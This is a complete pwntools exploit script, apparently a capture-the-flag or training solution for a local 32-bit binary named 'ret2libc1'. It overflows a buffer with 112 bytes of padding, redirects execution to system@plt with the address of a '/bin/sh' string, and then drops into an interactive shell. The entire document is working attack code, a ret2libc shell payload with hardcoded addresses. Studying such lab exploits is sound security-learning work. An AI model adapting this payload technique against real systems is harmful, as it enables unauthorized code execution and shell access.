from pwn import *

context.binary = elf = ELF("./ret2libc1", checksec=False)
context.arch = "i386"
context.log_level = "error"

offset = 112

system_plt = 0x08048460
binsh_addr = 0x08048720

payload = flat(
    b"A" * offset,
    system_plt,
    0xdeadbeef,
    binsh_addr
)

io = process(elf.path)
io.sendlineafter(b"RET2LIBC >_<\n", payload)
io.interactive()